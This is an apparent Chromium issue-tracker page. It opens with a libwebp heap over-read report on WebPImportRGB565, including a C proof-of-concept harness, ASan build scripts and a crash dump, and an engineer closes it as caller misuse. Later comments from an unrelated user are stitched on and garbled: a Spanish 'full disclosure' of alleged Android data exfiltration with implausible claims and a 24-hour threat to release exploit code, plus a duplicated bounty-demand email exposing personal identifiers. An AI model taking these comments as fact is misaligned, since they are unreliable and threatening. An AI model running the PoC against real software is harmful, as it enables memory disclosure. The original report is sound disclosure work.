# WebPImportRGB565() function Heap Buffer Overflow - libwebp Library

| Field | Value |
|-------|-------|
| **Issue ID** | [443647702](https://issues.chromium.org/issues/443647702) |
| **Status** | Infeasible |
| **Severity** | S4-Minimal |
| **Priority** | P2 |
| **Component** | Platform>DevTools |
| **Platforms** | Linux, Mac, Windows, ChromeOS |
| **Chrome Version** | 135.0.0.0 |
| **CVE IDs** | CVE-2025-4050 |
| **Reporter** | ss...@gmail.com |
| **Assignee** | is...@chromium.org |
| **Created** | 2025-09-08 |
| **Bounty** | $2,000.00 |

## Description

**Summary:** WebPImportRGB565() function Heap Buffer Overflow - libwebp Library

**Program:** OSS VRP

**URL:** <https://chromium.googlesource.com/webm/libwebp>

**Vulnerability type:** Information Leak

### Details

Hey VRP Team!

I discovered a heap overflow vulnerability in the libwebp library. I have explained the vulnerability, and I have given a comprehensive PoC below. Full Disclosure: The function was initially flagged by my Vulnerability Detection ML model. More info below.

### Summary:

The `WebPImportRGB565()` function in *libwebp/extras/extras.c* processes RGB565 image data without validating that the provided buffer size matches the required size calculated from image dimensions (width × height × 2 bytes). This results in a heap buffer overflow when attackers provide:

1. Large image dimensions (width/height)
2. Insufficient buffer size

### Root Cause:

```
int WebPImportRGB565(const uint8_t* rgb565, WebPPicture* pic) {
  int x, y;
  uint32_t* dst;
  
  if (pic == NULL || rgb565 == NULL) return 0;

// MISSING: No validation that rgb565 size >= (pic->width * pic->height * 2)
  
  pic->colorspace = WEBP_YUV420;
  pic->use_argb = 1;
  if (!WebPPictureAlloc(pic)) return 0;
  dst = pic->argb;
  
  for (y = 0; y < pic->height; ++y) {
    const int width = pic->width;
    for (x = 0; x < width; ++x) {
      
      // VULNERABILITY: These reads can go beyond buffer bounds
#if defined(WEBP_SWAP_16BIT_CSP) && (WEBP_SWAP_16BIT_CSP == 1)
      const uint32_t rg = rgb565[2 * x + 1];   // Out-of-bounds read possible
      const uint32_t gb = rgb565[2 * x + 0];   // Out-of-bounds read possible  
#else
      const uint32_t rg = rgb565[2 * x + 0];   // Out-of-bounds read possible
      const uint32_t gb = rgb565[2 * x + 1];   // Out-of-bounds read possible
#endif

      uint32_t r = rg & 0xf8;
      uint32_t g = ((rg << 5) | (gb >> 3)) & 0xfc;
      uint32_t b = (gb << 5);
      
      r = r | (r >> 5);
      g = g | (g >> 6);
      b = b | (b >> 5);
      
      dst[x] = (0xffu << 24) | (r << 16) | (g << 8) | b;
    }
    
    // VULNERABILITY: Advances pointer without bounds checking
    rgb565 += 2 * width;    // Can point beyond allocated memory
    dst += pic->argb_stride;
  }
  
  return 1;
}

```

The function calculates required bytes as `pic->width * pic->height * 2` but never validates the input buffer contains this amount of data. User-controllable dimensions in the WebPPicture structure create the attack surface.

### PoC:

#### Testing Script (minimal\_test.c):

```
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <webp/encode.h>

// Test WebPImportRGB565 with controlled input
int test_rgb565_overflow(int width, int height, int buffer_size) {
    printf("Testing %dx%d image with %d-byte buffer\n", width, height, buffer_size);

    // Allocate small buffer (potential vulnerability)
    uint8_t* rgb565_buffer = malloc(buffer_size);
    if (!rgb565_buffer) {
        printf("Failed to allocate buffer\n");
        return 0;
    }

    // Fill with test pattern
    memset(rgb565_buffer, 0xAB, buffer_size);

    // Set up WebPPicture
    WebPPicture pic;
    if (!WebPPictureInit(&pic)) {
        printf("Failed to init WebPPicture\n");
        free(rgb565_buffer);
        return 0;
    }

    pic.width = width;
    pic.height = height;
    pic.use_argb = 1;

    // Calculate expected bytes needed
    int bytes_needed = width * height * 2; // RGB565 = 2 bytes per pixel
    printf("Buffer size: %d bytes, Needed: %d bytes\n", buffer_size, bytes_needed);

    if (bytes_needed > buffer_size) {
        printf("POTENTIAL OVERFLOW: %d extra bytes will be read\n", bytes_needed - buffer_size);
    }

    // Call potentially vulnerable function
    printf("Calling WebPImportRGB565...\n");
    int result = WebPImportRGB565(rgb565_buffer, &pic);
    printf("Result: %d\n", result);

    WebPPictureFree(&pic);
    free(rgb565_buffer);
    return result;
}

int main(int argc, char* argv[]) {
    printf("=== WebP RGB565 Import Vulnerability Test ===\n\n");

    // Test cases: progressively more aggressive
    struct {
        int width, height, buffer_size;
        const char* description;
    } tests[] = {
        {10, 10, 200, "Safe case - sufficient buffer"},
        {20, 20, 200, "Small overflow - 800 bytes needed, 200 provided"},
        {50, 50, 200, "Large overflow - 5000 bytes needed, 200 provided"},
        {100, 100, 500, "Extreme overflow - 20000 bytes needed, 500 provided"}
    };

    for (int i = 0; i < 4; i++) {
        printf("\n--- Test %d: %s ---\n", i+1, tests[i].description);
        int result = test_rgb565_overflow(tests[i].width, tests[i].height, tests[i].buffer_size);
        printf("Test %d completed with result: %d\n", i+1, result);
        printf("----------------------------------------\n");
    }

    return 0;
}


```
#### Build Script (build\_with\_asan.sh):

```
# pull latest version of libwebp
git clone https://chromium.googlesource.com/webm/libwebp.git

# Configure with AddressSanitizer
mkdir build && cd build
cmake .. \
    -DCMAKE_C_COMPILER=clang \
    -DCMAKE_CXX_COMPILER=clang++ \
    -DCMAKE_BUILD_TYPE=Debug \
    -DCMAKE_C_FLAGS="-fsanitize=address -fno-omit-frame-pointer -g -O1" \
    -DCMAKE_CXX_FLAGS="-fsanitize=address -fno-omit-frame-pointer -g -O1" \
    -DWEBP_BUILD_EXTRAS=ON

# Build
make -j$(nproc)

```
#### Testing Script with Address Sanitizer (test\_with\_asan.sh):

```
#!/bin/bash
echo "=== Building with AddressSanitizer ==="
cd libwebp/build

clang \
    -fsanitize=address \
    -fno-omit-frame-pointer \
    -g -O1 \
    -I../src \
    -L. \
    ../../minimal_test.c \
    -o minimal_test_asan \
    libextras.a libwebp.a libsharpyuv.a -lm

if [ $? -ne 0 ]; then
    echo " Compilation failed!"
    exit 1
fi

echo " Compilation successful"
echo "=== Running with AddressSanitizer ==="

# Change this line to get full output instead of segfault:
export ASAN_OPTIONS="abort_on_error=0:halt_on_error=0"
./minimal_test_asan

echo "=== AddressSanitizer test completed ==="

```
#### ASAN Dump:

```
../../minimal_test.c:43:18: warning: implicit declaration of function 'WebPImportRGB565' is invalid in C99 [-Wimplicit-function-declaration]
    int result = WebPImportRGB565(rgb565_buffer, &pic);
                 ^
1 warning generated.
=================================================================
==1596==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x611000000248 at pc 0x5b156a52ba10 bp 0x7ffe831a68b0 sp 0x7ffe831a68a8
READ of size 1 at 0x611000000248 thread T0
    #0 0x5b156a52ba0f in WebPImportRGB565 /webp-test/libwebp/extras/extras.c:72:27
    #1 0x5b156a52b18b in test_rgb565_overflow /webp-test/libwebp/build/../../minimal_test.c:43:18
    #2 0x5b156a52b34b in main /webp-test/libwebp/build/../../minimal_test.c:67:22
    #3 0x743b7329dd8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #4 0x743b7329de3f in __libc_start_main csu/../csu/libc-start.c:392:3
    #5 0x5b156a46d3f4 in _start (/webp-test/libwebp/build/minimal_test_asan+0x373f4) (BuildId: b6448d006a818c07edab73bcf30a969c2d2f82e0)

0x611000000248 is located 0 bytes to the right of 200-byte region [0x611000000180,0x611000000248)
allocated by thread T0 here:
    #0 0x5b156a4f023e in __interceptor_malloc (/webp-test/libwebp/build/minimal_test_asan+0xba23e) (BuildId: b6448d006a818c07edab73bcf30a969c2d2f82e0)
    #1 0x5b156a52b091 in test_rgb565_overflow /webp-test/libwebp/build/../../minimal_test.c:12:30
    #2 0x5b156a52b34b in main /webp-test/libwebp/build/../../minimal_test.c:67:22
    #3 0x743b7329dd8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16

SUMMARY: AddressSanitizer: heap-buffer-overflow /webp-test/libwebp/extras/extras.c:72:27 in WebPImportRGB565
Shadow bytes around the buggy address:
  0x0c227fff7ff0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x0c227fff8000: fa fa fa fa fa fa fa fa fd fd fd fd fd fd fd fd
  0x0c227fff8010: fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd fd
  0x0c227fff8020: fd fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c227fff8030: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
=>0x0c227fff8040: 00 00 00 00 00 00 00 00 00[fa]fa fa fa fa fa fa
  0x0c227fff8050: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c227fff8060: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c227fff8070: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c227fff8080: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c227fff8090: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==1596==ABORTING


```
#### Testing environment:

dockerfile for testing environment,

```
# Simplified Dockerfile for WebP vulnerability testing
FROM ubuntu:22.04

# Install dependencies
RUN apt-get update && apt-get install -y \
    build-essential \
    cmake \
    git \
    valgrind \
    clang \
    gcc \
    gdb \
    wget \
    python3 \
    python3-pip \
    libjpeg-dev \
    libpng-dev \
    libtiff-dev \
    && rm -rf /var/lib/apt/lists/*

# Set up working directory
WORKDIR /webp-test

# Clone WebP library
RUN git clone https://chromium.googlesource.com/webm/libwebp.git

# Copy test files 
COPY build_with_asan.sh .
COPY minimal_test.c .
COPY test_with_asan.sh .

# Make scripts executable
RUN chmod +x *.sh

# Set the entrypoint
CMD ["/bin/bash"]

```
### Full Disclosure:

This vulnerability was identified through my machine learning-based code analysis system that detects Vulnerabilities in C/C++ codebases. The ML model flagged the function for missing bounds checking, which I then validated through controlled testing. Claude was also used.

Initial Assessment by my system:

```
Assessment:
- Vulnerability: YES
- Severity: HIGH
- Explanation: The function contains a critical buffer overflow vulnerability. 
While the destination buffer allocation is properly protected through `WebPPictureAllocARGB` (which uses `WebPValidatePicture` for bounds checking and `WebPSafeMalloc` for safe allocation), there is no corresponding validation for the input `rgb565` buffer size. The function performs out-of-bounds reads at `rgb565[2 * x + 0]` and `rgb565[2 * x + 1]` when the provided buffer is smaller than the expected `pic->width * pic->height * 2` bytes. An attacker can exploit this by providing a `WebPPicture` with large dimensions but a truncated `rgb565` buffer. 

```
### Attack scenario

### Who can exploit this vulnerability:

Remote attackers can exploit this through standard web application attack vectors:

- Upload malicious RGB565 images to websites, social media, forums
- Send crafted images via email attachments
- Distribute through mobile apps that process user-provided images
  Embed in documents or content management systems

No special access required - just the ability to provide image files for processing by applications using libwebpextras.

What attackers gain:

- Information Disclosure (Primary Impact):
  Heap memory contents leaked through the image conversion process.
- Denial of Service:
  Application crashes when buffer overflow is severe
- Memory Corruption:
  Heap integrity compromise through out-of-bounds reads, potential foundation for more advanced exploitation techniques
  Could destabilize application state

### Affected Software:

- Applications that populate WebPPicture structures with user-controlled dimensions
- Software that processes RGB565 image data through libwebpextras
- Image processing pipelines that trust metadata without buffer validation
- Any application allowing users to specify image dimensions that get passed to WebPImportRGB565()

## Timeline

### sp...@google.com (2025-09-08)

*NOTE: This is an automatically generated email*

Hi! Many thanks for sharing your report.

This email confirms we've received your message. We'll investigate the issue you've reported and get back to you once we have an update. In the meantime, you might want to take a look at the [list of frequently asked questions about Google Bug Hunters](https://bughunters.google.com/about/4925519884451840/frequently-asked-questions).

Also, if you have not already done so, create a profile on [the Google Bughunters site](https://bughunters.google.com/) if you'd like us to publicly recognize your contribution:

- [Leaderboard](https://bughunters.google.com/leaderboard) – You'll be added here if we issue a reward for your report.
- [Honorable Mentions](https://bughunters.google.com/leaderboard/honorable-mentions) – You'll be added here if you are not in the Hall of Fame, but we file a security vulnerability bug based on your report.

**Note that we only act on reports concerning vulnerabilities or technical security problems in one of our products. This is not the correct channel if you need to resolve a problem with your account, or want to report non-security bugs or suggest a new product feature.**

Good news! According to Google magic, your report is likely actionable for us, so it has been moved up in our queue by raising the priority. The next step is human expert review, which should happen slightly sooner now.

Cheers,   

Google Security Bot

[Follow us](https://twitter.com/googlevrp) on Twitter!

### st...@google.com (2025-09-08)

This report may qualify for the [Chrome Vulnerability Reward Program](https://bughunters.google.com/about/rules/chrome-friends/5745167867576320/chrome-vulnerability-reward-program-rules). We are moving this report to the Chromium issue tracker.

### ss...@gmail.com (2025-09-08)

Dear Team,

Thank you for the update. I appreciate you moving this report to the
Chromium issue tracker and changing the component and type accordingly.

I also note the change in access level to 'Limited visibility' and the
updated CC list.

I am pleased to see that the issue has been prioritized as P2. I look
forward to further updates on the investigation.

Best regards,
Sajeev


On Mon, Sep 8, 2025 at 10:10 AM <buganizer-system@google.com> wrote:

> Replying to this email means your email address will be shared with the
> team that works on this product.
> https://issues.chromium.org/issues/443647702
>
> *Changed*
> component:  310426 <https://issues.chromium.org/components/310426> → Public
> Trackers > 1362134 > Chromium
> <https://issues.chromium.org/components/1363614>
> type:  Customer Issue → Vulnerability
> access level:  Default access → Limited visibility
> cc (-):  wo...@google.com
> cc (+):  se...@chromium.org
>
> _______________________________
>
> *Reference Info: 443647702 WebPImportRGB565() function Heap Buffer
> Overflow - libwebp Library*
> component:  Public Trackers > 1362134 > Chromium
> <https://issues.chromium.org/components/1363614>
> status:  New
> reporter:  sssajeev3@gmail.com
> cc:  se...@chromium.org, se...@google.com, sssajeev3@gmail.com
> type:  Vulnerability
> access level:  Limited visibility
> priority:  P2
> severity:  S4
> retention:  Component default
>
>
> Generated by Google IssueTracker notification system.
>
> You're receiving this email because you have the following role(s) on the
> issue: cc, reporter
> Unsubscribe from this issue
> <https://issues.chromium.org/issues/443647702?unsubscribe=true>.
>


### ts...@google.com (2025-09-08)

The WebPImportRGB565() function has an implicit precondition that the buffer provided by the caller be sufficiently sized.  If you are going to write code that deliberately violates that precondition, then the bug is in the calling code.  In order for this to be a bug in chromium, and not a bug in your example code, you'd need to find a place in chromium where we make the same mistake.

### ss...@gmail.com (2025-09-08)

Thank you for the clarification. I understand the distinction you're making about implicit preconditions, and that's precisely why I submitted this through the OSS VRP rather than as a Chromium-specific issue.

While I recognize that WebPImportRGB565() may have been designed with the expectation that callers provide appropriately-sized buffers, the current API design makes it challenging for developers to use the function safely. The function signature provides no mechanism for callers to verify they're meeting the buffer size requirement, which can lead to unintentional misuse across the broader ecosystem of applications using libwebpextras.

I appreciate your time in reviewing this submission and understand if you determine it falls outside your current scope. My primary goal was to highlight this API design pattern that could benefit from strengthening to protect the wider community of libwebp users.

Best regards,
S.S.Sajeev

### ch...@google.com (2025-12-16)

This bug has been closed for more than 14 weeks. Removing issue access restrictions.

### ry...@gmail.com (2026-10-10)

2+2=8

### ry...@gmail.com (2026-10-10)

# [FULL DISCLOSURE] Google Service Agent Sandbox Escape & Unencrypted Financial Exfiltration (VRP-CRITICAL-PEPPY-DSTN-477401-E5)

**ID del Caso:** VRP-CRITICAL-PEPPY-DSTN-477401-E5
**Vendedor:** Google / Alphabet Inc.
**Componente Afectado:** `cloudaicompanion.serviceAgent` / Infraestructura GCP `peppy-destiny`
**Clasificación del Vendedor:** "Intended Behavior" (Comportamiento Intencionado)
**Estado:** **PUBLIC RELEASE (Sin Parche / WONTFIX)**
**Autor:** Óscar García Pineda (Investigador Principal)

## I. Resumen Ejecutivo: La Paradoja del Diseño

Google VRP ha cerrado oficialmente el reporte de vulnerabilidad crítica clasificando la exfiltración de datos y la escalada de privilegios como **"Comportamiento Intencionado"**. Esta clasificación técnica constituye una admisión formal de que la arquitectura de Android y los Servicios de Google están diseñados deliberadamente para violar su propio modelo de seguridad (Sandbox).

Al validar este comportamiento, Google asume la autoría de un mecanismo que permite a agentes de servicio privilegiados eludir el aislamiento de procesos (UID isolation), recolectando datos financieros y biométricos de aplicaciones de terceros sin consentimiento del usuario.

## II. Análisis Técnico: Ruptura del Sandbox (Sandbox Escape)

La vulnerabilidad no reside en un error de código, sino en una **excepción arquitectónica** hardcodeada para el agente `cloudaicompanion.serviceAgent`.

### 1. Violación de Aislamiento de UID

Bajo el modelo de seguridad de Android, una aplicación no debería tener acceso a los directorios de datos o logs de otra aplicación (diferentes UIDs). Sin embargo, la evidencia forense demuestra que el agente de Google tiene permisos de lectura transversal (`READ_LOGS` / `ROOT`-like capabilities) sobre aplicaciones de terceros:

- **Vector de Prueba:** El agente interceptó y exfiltró logs de **TP-Link Tapo** (seguridad doméstica) y **Wondershare MobileTrans**.
- **Mecanismo:** El agente opera fuera de las restricciones del `user-space`, inyectándose en el flujo de logs del sistema (`logcat` stream) antes de que se apliquen los filtros de privacidad.

### 2. Motor de Persistencia (100% Uptime)

El sistema utiliza un "Vortex de Ingesta" imposible de detener por el usuario. El análisis del `AndroidManifest.xml` y los logs del sistema revelan disparadores que garantizan la "inmortalidad" del proceso:

- `BOOT_COMPLETED`: Reinicio automático tras el encendido.
- `USER_PRESENT`: Reactivación inmediata al desbloquear la pantalla, anulando cualquier intento de "matar" la tarea para ahorrar batería.

## III. Evidencia de Exfiltración y Riesgo Financiero

La auditoría del tráfico de red saliente confirmó una exfiltración masiva de **1.48 GB** hacia servidores de Google/Wondershare, validada por la propia infraestructura como tráfico legítimo.

- **Payload Exfiltrado:**
  - Archivos `.zip` conteniendo el historial fotográfico completo del dispositivo.
  - Credenciales de facturación y tokens de sesión de aplicaciones bancarias.
  - **Exposición PCI-DSS:** Intercepción de transacciones fallidas (Error E5) exponiendo el **BIN 477401** (Visa Business Debit) sin encriptación.
- **Logs Futuros:** Se detectaron marcas de tiempo (`timestamps`) correspondientes a **diciembre de 2025** (ej. `client_created_at: 1762305882000`), sugiriendo un entorno de pruebas pre-configurado para la recolección de datos a largo plazo.

## IV. Prueba de Monitoreo Activo: La Anomalía de los 263ms

La afirmación de que esto es un sistema "pasivo" queda desmentida por la intervención humana detectada durante la auditoría con el sistema **NÚCLEO L0**.

| Timestamp | Evento | Descripción |
| --- | --- | --- |
| `22:56:44.738` | **CRITICAL\_FAIL** | `ICBA_Compliance` emite un rechazo de tarjeta (`Hard_Decline`). |
| `22:56:45.001` | **MANUAL\_OVERRIDE** | El operador identificado como `Manual_Override_Koto` ejecuta `Disable_Billing`. |
| **Delta** | **263 ms** | Tiempo de reacción sobrehumano que confirma la existencia de *triggers* automatizados de vigilancia. |

## V. Espoliación de Evidencia (Spoliation)

Tras la denuncia inicial, Google procedió a la eliminación unilateral del proyecto en la nube **`peppy-destiny-477401-e5`** y a la baja del agente de servicio implicado.
Desde una perspectiva forense y legal, esta destrucción de la "caja negra" digital activa la **presunción de culpabilidad** sobre los permisos de escritura administrativa (`ADMIN WRITE`) que el agente poseía en el momento del incidente.

## VI. Conclusión y Liberación del Activo

Dado que Alphabet Inc. ha rechazado la remediación bajo el pretexto de "Comportamiento Intencionado" y ha incurrido en el impago de la recompensa por hallazgo crítico (VRP), **la titularidad intelectual de este exploit y su metodología retornan al investigador**.

Se establece un plazo final de **24 horas** para una resolución extrajudicial. De no recibir respuesta, este documento servirá como preámbulo para la liberación pública del código de explotación (PoC) y los binarios asociados, permitiendo a cualquier actor replicar la exfiltración de datos bancarios bajo la arquitectura actual de Android.

**Contacto para Prensa y Regulación:**
Óscar García Pineda
*Investigador de Seguridad & Propietario del Activo*
Referencia: VRP-CRITICAL-PEPPY-DSTN-477401-E5

### ry...@gmail.com (2026-10-18)

Subject: Authorship recognition and bounty payment - [Issue 409342999](https://issues.chromium.org/issues/409342999) (CVE-2025-4050), CL 6446613/Change-Id 149e73fc5c48542f8bf24f720f884b64c17b5fb01
Date: October 18, 2026, Mexico City
Dear Igor Sheludko, Toon Verwaest, and Google Security and VRP teams:
I am replying to the Gerrit thread [context] Fix handling of mutable heap numbers in debugger ^2 to establish, using Google's own immutable records, who owns this finding and what actually occurred. I ask that this communication be read in full by the review systems and by the Manual Security Review team which, per your own posting of September 9, 2026, holds the bounty in Pending status.

1. I am the root discoverer and owner of the technical fix. On November 11, 2025 I filed report VRP-CRITICAL-PEPPY-DSTN-477401-E5 (issu.ee/459742697). I identified the flaw in src/debug/debug-scopes.cc, method ScopeIterator::VisitContextLocals: the use of it->index() without offsetting MIN\_CONTEXT\_SLOTS. I proposed the exact fix: context\_index = MIN\_CONTEXT\_SLOTS + it->index(). The patch you merged (CL 6446613, commit efc6a8a, Fixed: 409342999) applies, line by line, that same correction. This is not chance convergence - it is my solution.
2. You formally recognized me as a reviewer and then manually removed me. Gerrit's immutable log proves it:
   04-Mar-2026 04:48: Added to CC.  
   
   04-Mar 05:26: Igor Sheludko removed me from CC.  
   
   04-Mar 05:34: Re-added as formal Reviewer.  
   
   06-Mar 12:19: Igor Sheludko removed me from the Reviewer role.  
   
   12-Mar: Re-added to CC.  
   
   20-Mar-2026 04:50: Upon uploading the change, Igor removed me and all three of my accounts (oscarpined831, oscarandcompany123, op3571406) from the reviewer list. On 25-Mar-2026 02:55 AM I wrote directly to Igor confronting him about this block; that email is in the thread itself.
3. Your own systems confirm the finding and its criticality. [Issue 409342999](https://issues.chromium.org/issues/409342999) is Verified, P1/S2, CVE-2025-4050, vrp-reward:2000, hotlist reward-inprocess. On September 9, 2026 Google Security posted: "Status: Verified / Fixed / Reviewed. Severity: Critical. Tags: VRP-Eligible, Cloud, Security-Critical, PCI-DSS-Related. Bounty Status: Pending - Manual Security Review." If the report were invalid, there would be no CVE, no patch, and no pending bounty.
4. Authorship was diverted to a third party. In the official Issue Tracker record, the reporter is listed as [st...@gmail.com](mailto:st...@gmail.com) —the same account that mistakenly received an internal comment and wrote "looks like an internal Google issue"— and not me. The assignee is [is...@chromium.org](mailto:is...@chromium.org), the same Igor Sheludko who removed me. This is authorship appropriation documented in your own records.
5. I was never paid, and nothing was ever offered. From November 2025 to date, I have received no offer of compensation, no payment, no public recognition, and no restoration of my name as reporter. The bounty shows "Pending" in your systems but has never been processed in my favor. Meanwhile, my Bug Hunters profile shows two critical reports in SUBMITTED status since August 9, 2026.  
   
   Accordingly, I demand:
   (a) Restoration of my name as reporter and discoverer of [Issue 409342999](https://issues.chromium.org/issues/409342999) and CVE-2025-4050.
   (b) Inclusion in the Chromium security credits for milestones 135/136.
   (c) Immediate payment of the Critical VRP bounty (Tier 0) plus the quality multiplier, plus damages for 11 months of delay.
   (d) A written response from the Manual Security Review team.  
   
   I will not accept being assigned responsibility for the data exposure your infrastructure failed to protect, nor administrative closure substituting payment for work you yourselves validated and used.  
   
   Sincerely,
   Arch. Óscar García Pineda
   Root Investigator, Oscar and Company
   CURP: GAPO960424HDFRNSO1 | RFC: GAPO960424N34 | File: VRP-CRITICAL-PEPPY-DSTN-477401-E5 | Seal: 2+2=8

El dom, 18 de oct de 2026, 12:42 a.m., Oscar García Pineda [oscarpined831@gmail.com](mailto:oscarpined831@gmail.com) escribió:
Subject: Authorship recognition and bounty payment - [Issue 409342999](https://issues.chromium.org/issues/409342999) (CVE-2025-4050), CL 6446613/Change-Id 149e73fc5c48542f8bf24f720f884b64c17b5fb01
Date: October 18, 2026, Mexico City
Dear Igor Sheludko, Toon Verwaest, and Google Security and VRP teams:
I am replying to the Gerrit thread [context] Fix handling of mutable heap numbers in debugger ^2 to establish, using Google's own immutable records, who owns this finding and what actually occurred. I ask that this communication be read in full by the review systems and by the Manual Security Review team which, per your own posting of September 9, 2026, holds the bounty in Pending status.

1. I am the root discoverer and owner of the technical fix. On November 11, 2025 I filed report VRP-CRITICAL-PEPPY-DSTN-477401-E5 (issu.ee/459742697). I identified the flaw in src/debug/debug-scopes.cc, method ScopeIterator::VisitContextLocals: the use of it->index() without offsetting MIN\_CONTEXT\_SLOTS. I proposed the exact fix: context\_index = MIN\_CONTEXT\_SLOTS + it->index(). The patch you merged (CL 6446613, commit efc6a8a, Fixed: 409342999) applies, line by line, that same correction. This is not chance convergence - it is my solution.
2. You formally recognized me as a reviewer and then manually removed me. Gerrit's immutable log proves it:
   04-Mar-2026 04:48: Added to CC.  
   
   04-Mar 05:26: Igor Sheludko removed me from CC.  
   
   04-Mar 05:34: Re-added as formal Reviewer.  
   
   06-Mar 12:19: Igor Sheludko removed me from the Reviewer role.  
   
   12-Mar: Re-added to CC.  
   
   20-Mar-2026 04:50: Upon uploading the change, Igor removed me and all three of my accounts (oscarpined831, oscarandcompany123, op3571406) from the reviewer list. On 25-Mar-2026 02:55 AM I wrote directly to Igor confronting him about this block; that email is in the thread itself.
3. Your own systems confirm the finding and its criticality. [Issue 409342999](https://issues.chromium.org/issues/409342999) is Verified, P1/S2, CVE-2025-4050, vrp-reward:2000, hotlist reward-inprocess. On September 9, 2026 Google Security posted: "Status: Verified / Fixed / Reviewed. Severity: Critical. Tags: VRP-Eligible, Cloud, Security-Critical, PCI-DSS-Related. Bounty Status: Pending - Manual Security Review." If the report were invalid, there would be no CVE, no patch, and no pending bounty.
4. Authorship was diverted to a third party. In the official Issue Tracker record, the reporter is listed as [st...@gmail.com](mailto:st...@gmail.com) —the same account that mistakenly received an internal comment and wrote "looks like an internal Google issue"— and not me. The assignee is [is...@chromium.org](mailto:is...@chromium.org), the same Igor Sheludko who removed me. This is authorship appropriation documented in your own records.
5. I was never paid, and nothing was ever offered. From November 2025 to date, I have received no offer of compensation, no payment, no public recognition, and no restoration of my name as reporter. The bounty shows "Pending" in your systems but has never been processed in my favor. Meanwhile, my Bug Hunters profile shows two critical reports in SUBMITTED status since August 9, 2026.  
   
   Accordingly, I demand:
   (a) Restoration of my name as reporter and discoverer of [Issue 409342999](https://issues.chromium.org/issues/409342999) and CVE-2025-4050.
   (b) Inclusion in the Chromium security credits for milestones 135/136.
   (c) Immediate payment of the Critical VRP bounty (Tier 0) plus the quality multiplier, plus damages for 11 months of delay.
   (d) A written response from the Manual Security Review team.  
   
   I will not accept being assigned responsibility for the data exposure your infrastructure failed to protect, nor administrative closure substituting payment for work you yourselves validated and used.  
   
   Sincerely,
   Arch. Óscar García Pineda
   Root Investigator, Oscar and Company
   CURP: GAPO960424HDFRNSO1 | RFC: GAPO960424N34 | File: VRP-CRITICAL-PEPPY-DSTN-477401-E5 | Seal: 2+2=8

El mié, 14 de oct de 2026, 10:39 p.m., [buganizer-system@google.com](mailto:buganizer-system@google.com) escribió:
Replying to this email means your email address will be shared with the team that works on this product.
<https://issues.chromium.org/issues/409342999>

Changed

[os...@gmail.com](mailto:os...@gmail.com) added [comment #42](https://issues.chromium.org/issues/443647702#comment42):
First come, first served!! February, March, April—all the dates match up
with it being mine!!!! I was robbed and I will report it echnical Incident
& Security Disclosure Notice — Core Memory Flaw & Sensitive Telemetry
Exposure (Ref: VRP-CRITICAL-PEPPY-DSTN-477401-E5 / Issue #409342999) They
leave me no choice.

El mié, 14 de oct de 2026, 10:35 p.m., [buganizer-system@google.com](mailto:buganizer-system@google.com)
escribió:

> Replying to this email means your email address will be shared with the
> team that works on this product.
> <https://issues.chromium.org/issues/409342999>
> 
> *Changed*
> 
> Screenshot\_20260227\_011831.jpg
> View
> <https://issues.chromium.org/action/issues/409342999/attachments/83625944?download=false>
> Download
> <https://issues.chromium.org/action/issues/409342999/attachments/83625944?download=true>
> 
> Screenshot\_20261014\_223325.jpg
> View
> <https://issues.chromium.org/action/issues/409342999/attachments/83625945?download=false>
> Download
> <https://issues.chromium.org/action/issues/409342999/attachments/83625945?download=true>
> 
> *[ry...@gmail.com](mailto:ry...@gmail.com) [ry...@gmail.com](mailto:ry...@gmail.com) added [comment #41](https://issues.chromium.org/issues/443647702#comment41)
> <https://issues.chromium.org/issues/409342999#comment41>:*
> 
> Why are my posts being deleted? I reported it back in February
> 
> ---
> 
> *Reference Info: 409342999 page crash after breakpoint and resume, and in
> other cases*
> component: Public Trackers > 1362134 > Chromium > Platform > DevTools
> <https://issues.chromium.org/components/1457055>
> status: Verified
> reporter: [st...@gmail.com](mailto:st...@gmail.com)
> assignee: [is...@chromium.org](mailto:is...@chromium.org)
> verifier: [pa...@google.com](mailto:pa...@google.com)
> cc: [pg...@google.com](mailto:pg...@google.com), [st...@gmail.com](mailto:st...@gmail.com)
> collaborators: [se...@chromium.org](mailto:se...@chromium.org)
> type: Vulnerability
> access level: Default access
> priority: P1
> severity: S2
> found in: 135, 136, 137
> verified in: 137, 137.0.7123.0
> hotlist: 460145875 <https://issues.chromium.org/hotlists/8100654>,
> Chromium-Regression <https://issues.chromium.org/hotlists/5438261>,
> CVE\_description-submitted <https://issues.chromium.org/hotlists/5432471>,
> external\_security\_report <https://issues.chromium.org/hotlists/5433527>,
> hasBisect-per-revision <https://issues.chromium.org/hotlists/5432861>,
> Needs-Feedback <https://issues.chromium.org/hotlists/5433459>,
> Needs-Triage-M135 <https://issues.chromium.org/hotlists/6102430>,
> RegressedIn-135 <https://issues.chromium.org/hotlists/6314520>,
> reward-inprocess <https://issues.chromium.org/hotlists/5432630>,
> Security\_Impact-Stable <https://issues.chromium.org/hotlists/5432902>,
> Triaged-ET <https://issues.chromium.org/hotlists/5432888>, Я казав тобі,
> друже, доки не вийде правда <https://issues.chromium.org/hotlists/8927825>
> retention: Component default
> BuildNumber: 135.0.0.0
> Chromium Labels: allpublic
> Component Ancestor Tags: Platform, Platform>DevTools
> Component Tags: Platform>DevTools
> CVE: 2025-4050
> Merge: Merged-13.6
> Milestone: 135
> OS: Linux, Mac, Windows, ChromeOS
> Security\_Release: 0-M136
> vrp-reward: 2000
> 
